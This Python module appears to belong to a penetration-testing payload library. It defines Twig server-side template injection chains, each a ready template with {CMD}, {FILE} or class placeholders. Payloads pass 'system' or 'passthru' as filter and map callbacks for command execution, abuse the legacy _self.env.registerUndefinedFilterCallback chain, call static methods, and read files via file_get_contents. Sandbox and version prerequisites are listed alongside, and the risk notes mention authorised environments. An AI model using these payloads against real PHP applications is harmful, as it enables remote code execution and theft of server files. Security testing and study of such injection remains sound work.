"""Twig object-chain skeletons."""

from __future__ import annotations

from .base import chain

_SANDBOX_PREREQ = "需 filter/map 未被沙箱禁止（SandboxExtension 白名单与函数禁用）"
FILTER_NOTE = "依赖 filter/map 回调与函数可用；SandboxExtension 白名单、Twig 版本与 PHP 配置都会改变行为。"

CHAINS = (
    chain(
        id="twig-filter-system",
        engine="twig",
        name="Twig |filter('system') 回调",
        category="rce",
        chain_skeleton="{{ ['{CMD}']|filter('system') }}",
        entry_object="数组字面量 ['{CMD}']",
        steps=(
            "用数组字面量承载 {CMD} 占位字符串",
            "经 filter 过滤器把 system 作为回调应用到数组元素",
            "观察回调返回值/输出以确认执行语义",
        ),
        engine_version="Twig 2.x / 3.x",
        prerequisites=(_SANDBOX_PREREQ, "system 函数未被 disable_functions 禁用"),
        limitations=FILTER_NOTE + " 仅适用于允许数组与 filter 的表达式上下文。",
        placeholder_names=("CMD",),
        risk_note="filter 未被沙箱禁止时才有回调面；Twig 版本或自定义扩展可能移除该过滤器。",
    ),
    chain(
        id="twig-map-system",
        engine="twig",
        name="Twig |map('system') 回调",
        category="rce",
        chain_skeleton="{{ ['{CMD}']|map('system')|join(',') }}",
        entry_object="数组字面量 ['{CMD}']",
        steps=(
            "用 ['{CMD}'] 承载命令占位字符串",
            "经 map 把 system 作为逐元素回调",
            "用 join(',') 汇总返回值",
        ),
        engine_version="Twig 2.x / 3.x",
        prerequisites=(_SANDBOX_PREREQ, "system 函数可用且未被 disable_functions 禁用"),
        limitations=FILTER_NOTE + " map 在旧版本支持回调字符串，新版本更偏向箭头函数；需按版本核对。",
        placeholder_names=("CMD",),
        risk_note="与 filter 链同类但使用 map；需 filter/map 未被沙箱禁止。",
    ),
    chain(
        id="twig-filter-passthru",
        engine="twig",
        name="Twig |filter('passthru') 回调",
        category="rce",
        chain_skeleton="{{ ['{CMD}']|filter('passthru') }}",
        entry_object="数组字面量 ['{CMD}']",
        steps=(
            "用数组承载 {CMD}",
            "经 filter('passthru') 触发 passthru 回调",
            "按目标 PHP 配置观察输出/返回值",
        ),
        engine_version="Twig 2.x / 3.x",
        prerequisites=(_SANDBOX_PREREQ, "passthru 未被 disable_functions 禁用"),
        limitations=FILTER_NOTE + " passthru 常被 disable_functions 禁用；输出缓冲配置也影响观察。",
        placeholder_names=("CMD",),
        risk_note="依赖 passthru 可用；与 system 链可互作替代验证。",
    ),
    chain(
        id="twig-undefined-filter",
        engine="twig",
        name="Twig registerUndefinedFilterCallback 旧版链",
        category="rce",
        chain_skeleton="{{ _self.env.registerUndefinedFilterCallback('system') }}{{ _self.env.getFilter('{CMD}') }}",
        entry_object="_self.env（Twig Environment）",
        steps=(
            "调用 _self.env.registerUndefinedFilterCallback('system') 注册未定义过滤器回调",
            "调用 _self.env.getFilter('{CMD}') 触发回调",
            "观察返回值/输出",
        ),
        engine_version="Twig 1.x / 2.x 旧版本",
        prerequisites=("_self.env 可访问", "Environment 方法未被沙箱/白名单限制", "registerUndefinedFilterCallback API 仍存在"),
        limitations="Twig 3.x 默认不再暴露该旧 API；SandboxExtension 与扩展白名单会阻止 Environment 方法。",
        placeholder_names=("CMD",),
        risk_note="旧版本特性；Twig 3.x 通常不适用，需先确认实际版本与 _self.env 可达性。",
    ),
    chain(
        id="twig-static-call",
        engine="twig",
        name="Twig 静态方法调用占位",
        category="static_call",
        chain_skeleton="{{ ['{ARGS}']|filter('{CLASS}::{METHOD}') }}",
        entry_object="数组字面量 ['{ARGS}'] + 可调用标识 {CLASS}::{METHOD}",
        steps=(
            "用数组承载 {ARGS}",
            "把 {CLASS}::{METHOD} 作为 callable 字符串交给 filter",
            "按目标类/方法签名核对是否可调用",
        ),
        engine_version="Twig 2.x / 3.x",
        prerequisites=(_SANDBOX_PREREQ, "目标静态方法为 public 且 callable", "{CLASS} 已加载"),
        limitations="并非所有静态方法都能作为 filter 回调；需要 PHP 版本、类 autoload 与方法签名兼容，沙箱常阻止静态调用。",
        placeholder_names=("ARGS", "CLASS", "METHOD"),
        risk_note="静态方法链高度依赖类加载与 PHP callable 规则；不保证任意 {CLASS}::{METHOD} 可用。",
    ),
    chain(
        id="twig-file-read",
        engine="twig",
        name="Twig 文件读取回调占位",
        category="file_read",
        chain_skeleton="{{ ['{FILE}']|filter('file_get_contents')|join('') }}",
        entry_object="数组字面量 ['{FILE}']",
        steps=(
            "用数组承载文件路径占位 {FILE}",
            "经 filter 将 file_get_contents 作为回调",
            "用 join 汇总输出文件内容",
        ),
        engine_version="Twig 2.x / 3.x",
        prerequisites=(_SANDBOX_PREREQ, "file_get_contents 未被禁用", "open_basedir 允许读取该路径"),
        limitations="受 PHP open_basedir、文件权限与 disable_functions 限制；filter 回调被禁则不适用。",
        placeholder_names=("FILE",),
        risk_note="路径需由用户在授权环境替换；沙箱/可用函数与文件权限都可能阻止读取。",
    ),
    chain(
        id="twig-sandbox-note",
        engine="twig",
        name="Twig SandboxExtension 说明",
        category="sandbox_bypass",
        chain_skeleton="{# SandboxExtension 白名单限制 tags / filters / functions / methods / properties；filter/map 若未列入白名单则不可回调；Twig < 3.3.8 的 sort 相关绕过属历史已知问题 #}",
        entry_object="不适用（说明性条目）",
        steps=(
            "确认 SandboxExtension 是否启用以及 allowedTags/allowedFilters/allowedFunctions/allowedMethods/allowedProperties",
            "确认被禁函数的替代链（如 filter/map）是否在白名单内",
            "若版本 < 3.3.8，核对公开 CVE 与官方修复说明，不把历史问题当作所有版本的通用绕过",
        ),
        engine_version="Twig 1.x - 3.x（安全修复版本见官方公告）",
        prerequisites=("已确认 SandboxExtension 策略", "已核对实际 Twig 版本"),
        limitations="仅作知识提示，不是可执行载荷；白名单/custom extension 的配置差异远大于版本号差异。",
        placeholder_names=(),
        risk_note="Sandbox 限制比版本号更关键；不要在未核对公告与版本的情况下假定绕过成立。",
    ),
)

__all__ = ["CHAINS"]
